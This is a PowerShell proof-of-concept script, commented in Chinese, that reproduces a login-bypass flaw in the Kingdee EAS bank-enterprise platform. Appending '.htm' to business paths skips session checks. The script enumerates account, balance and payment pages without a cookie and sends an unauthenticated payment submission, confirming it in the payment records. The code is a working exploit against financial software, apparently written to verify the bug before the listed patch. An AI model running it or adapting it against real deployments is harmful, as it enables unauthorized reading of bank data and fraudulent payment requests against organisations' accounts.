# 金蝶 EAS 银企平台 · 后缀绕过登录校验 —— 复现脚本（PowerShell 版，补丁 PT182962 修复）
# 机制：LoginInterceptor 对末段含「.」且非 .jsp 的 URI 不查 session；DefaultDispatcher 路由前剥掉 (?i)\.htm$ 再匹配 handler
# 报告：一、后缀矩阵  二、业务面  三、付款提交（随机标记落库复核）→ 判定。全程不带 Cookie / Referer，付款只发一笔 1.23 CNY。
$Base = 'http://127.0.0.1:5389'
if ($args -and $args[0]) { $Base = $args[0] }
$NoPay = $args -contains '--no-pay'
$PayerAcc = '6222000000000099'; $PayeeAcc = '6222000000000099'; $Amount = '1.23'
$Tag = [Guid]::NewGuid().ToString('N').Substring(0, 12)
$Modules = @('payment','balance','receipt','query-pay','detail','hisBalance','fixedbalance','fixeddetail','currentfixed','margindetail','marginbalance','listAvailableBanks','listLogins','linkpayment','query-linkpay')
$Suffixes = @('', '.htm', '.HTM', '.html', '.foo', '.jsp')
$Marker = '银行前置机列表'

function Send($method, $url, $body) {
  $req = [System.Net.HttpWebRequest]::Create($url)
  $req.AllowAutoRedirect = $false; $req.Timeout = 30000; $req.Method = $method
  $req.UserAgent = 'ebg-suffix-check/1.0'
  if ($body) {
    $req.ContentType = 'application/x-www-form-urlencoded'
    $b = [System.Text.Encoding]::UTF8.GetBytes($body); $req.ContentLength = $b.Length
    $s = $req.GetRequestStream(); $s.Write($b, 0, $b.Length); $s.Close()
  }
  try { $resp = $req.GetResponse() } catch [System.Net.WebException] { $resp = $_.Exception.Response }
  if (-not $resp) { return @{ code = -1; loc = ''; body = '' } }
  $code = [int]$resp.StatusCode; $loc = $resp.Headers['Location']; if ($loc) { $loc = $loc.Trim() } else { $loc = '' }
  $sr = New-Object System.IO.StreamReader($resp.GetResponseStream(), [System.Text.Encoding]::UTF8)
  $text = $sr.ReadToEnd(); $resp.Close()
  return @{ code = $code; loc = $loc; body = $text }
}
function W($s) { $w = 0; foreach ($ch in "$s".ToCharArray()) { $c = [int]$ch; if (($c -ge 0x1100 -and $c -le 0x115F) -or ($c -ge 0x2E80 -and $c -le 0xA4CF) -or ($c -ge 0xAC00 -and $c -le 0xD7A3) -or ($c -ge 0xF900 -and $c -le 0xFAFF) -or ($c -ge 0xFE30 -and $c -le 0xFF60)) { $w += 2 } else { $w += 1 } }; $w }
function Row($cells, $widths) { $line = '   '; for ($i = 0; $i -lt $cells.Count; $i++) { $t = "$($cells[$i])"; $line += $t + (' ' * [Math]::Max(0, $widths[$i] - (W $t))) }; $line.TrimEnd() }
function Hr($t) { ''; ('-' * 74); $t; ('-' * 74) }

('=' * 74); ' 金蝶 EAS 银企平台 · 后缀绕过登录校验        补丁 PT182962 修复'; ('=' * 74)
" 目标        $Base"
" 时间        $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
" 会话        不带 Cookie、不带 Referer"
" 随机标记    $Tag"
' 原理        LoginInterceptor：末段含「.」且非 .jsp 结尾 → 不查 session'
'             DefaultDispatcher：路由前 strip 掉 (?i)\.htm$ → 对回真实 handler'
'             ⇒ 业务路径加 .htm：登录检查看不见，路由器却送回业务方法'

# 一、后缀矩阵
Hr '一、后缀矩阵   同一 handler，只改末段（无 Cookie  GET /business/listLogins<末段>）'
Row @('末段','登录检查','路由','HTTP','观察') @(10,12,10,8,0)
$matrix = @{}
foreach ($s in $Suffixes) {
  $r = Send 'GET' "$Base/business/listLogins$s" $null; $matrix[$s] = $r
  if ($r.code -eq 302 -and $r.loc -like '*/user/*') { $check='查'; $route='—'; $note='跳转 /user/，未登录被挡' }
  elseif ($r.code -eq 200 -and $r.body.Contains($Marker)) { $check='跳过'; $route='命中'; $note=("{0} B，拿到「{1}」页" -f $r.body.Length, $Marker) }
  elseif ($r.code -eq 404) { $check='跳过'; $route='未命中'; $note='路由器只剥 .htm$，无映射 → 404' }
  else { $check='?'; $route='?'; $note="意外响应 $($r.code)" }
  Row @($(if ($s) { $s } else { '(无)' }), $check, $route, $r.code, $note) @(10,12,10,8,0)
}
'   读法：带点非 .jsp 的末段全部跳过了登录检查；其中只有 .htm（忽略大小写）能被路由回业务方法'
$ctrl = $matrix['']; $htm = $matrix['.htm']
$Bypass = ($ctrl.code -eq 302 -and $ctrl.loc -like '*/user/*' -and $htm.code -eq 200 -and $htm.body.Contains($Marker))

# 二、业务面
Hr '二、业务面   无 Cookie  GET /business/<模块>  对照组 = 同路径不加后缀'
Row @('模块','不加后缀','.htm','页面大小') @(22,16,8,0)
$opened = 0
foreach ($m in $Modules) {
  $r0 = Send 'GET' "$Base/business/$m" $null; $r1 = Send 'GET' "$Base/business/$m.htm" $null
  $c0 = if ($r0.code -eq 302 -and $r0.loc -like '*/user/*') { "$($r0.code) → /user/" } else { "$($r0.code)" }
  if ($r1.code -eq 200) { $opened++ }
  $size = if ($r1.code -eq 200) { "{0} B" -f $r1.body.Length } else { '-' }
  Row @($m, $c0, $r1.code, $size) @(22,16,8,0)
}
"   匿名可读的业务页：$opened/$($Modules.Count)（不加后缀的对照组全部应被弹到 /user/）"

# 三、付款提交
$PayResult = '未执行'; $PayNote = ''
if (-not $NoPay) {
  Hr '三、付款提交   无 Cookie  POST，1.23 CNY，随机标记写入 desc 字段'
  $q = "$Base/business/query-pay/query.htm?page=1&pageSize=50"
  $before = (Send 'GET' $q $null).body
  $e = { param($x) [System.Uri]::EscapeDataString($x) }
  $body = "payerAccNo=$PayerAcc&payeeAccNo=$PayeeAcc&payeeAccName=$(& $e 'VRX test')&payeeType=company&payeeCountry=CN&payeeProvince=$(& $e '广东')&payeeCity=$(& $e '深圳')&payeeBankName=$(& $e 'VRX测试银行')&payeeCnapsCode=102100099996&payeeBankAddr=VRX&payeeAreaCode=0755&amount=$Amount&currency=CNY&feeType=0&subBizType=pay&use=$(& $e '业务支付')&useCode=-1&desc=VRX-$Tag&verifyField=verifyField&bookingDate=$(Get-Date -Format yyyyMMdd)&tokenKey=1"
  $r0 = Send 'POST' "$Base/business/payment" $body; $r1 = Send 'POST' "$Base/business/payment.htm" $body
  Row @('路径','HTTP','响应') @(28,8,0)
  $c0 = if ($r0.code -eq 302) { "跳转 $($r0.loc)（未登录，未受理）" } else { $r0.body.Substring(0, [Math]::Min(60, $r0.body.Length)) }
  Row @('/business/payment', $r0.code, $c0) @(28,8,0)
  Row @('/business/payment.htm', $r1.code, $r1.body.Trim().Substring(0, [Math]::Min(160, $r1.body.Trim().Length))) @(28,8,0)
  $status = if ($r1.body -match '"status":"(success|error)"') { $Matches[1] } else { '' }
  $msg = if ($r1.body -match '"statusMsg":"([^"]*)"') { $Matches[1] } elseif ($r1.body -match '"data":"([^"]*)"') { $Matches[1] } else { $r1.body.Trim() }
  $after = (Send 'GET' $q $null).body
  $rec = if ($after.Contains($Tag) -and -not $before.Contains($Tag)) { '落库复核：付款记录中找到本次随机标记' } else { '落库复核：付款记录中未找到本次随机标记' }
  if ($r1.code -eq 200 -and $status -eq 'success') { $PayResult = '已提交成功'; $PayNote = "后端返回「$msg」；$rec" }
  elseif ($r1.code -eq 200 -and $status -eq 'error') {
    $where = if ($msg -like '*许可*') { '停在许可检查（本靶机未导入 license）' } elseif ($msg -like '*账号*') { '停在账号校验（本靶机未配置该付款账号）' } else { "后端业务层返回：$msg" }
    $PayResult = '已到达后端业务层'; $PayNote = "穿过登录检查 → EBService.pay()，$where；$rec"
  }
  elseif ($r1.code -eq 302) { $PayResult = '未复现'; $PayNote = '带后缀的请求仍被弹到登录页' }
  else { $PayResult = '未复现'; $PayNote = "HTTP $($r1.code)" }
}

# 判定
Hr '判定'
'   登录校验绕过        ' + $(if ($Bypass) { '成立' } else { '不成立' })
"   业务页面匿名可读    $opened/$($Modules.Count)"
if ($PayNote) { "   付款请求            $PayResult"; "                      $PayNote" }
''
if ($Bypass) { exit 0 } else { exit 1 }
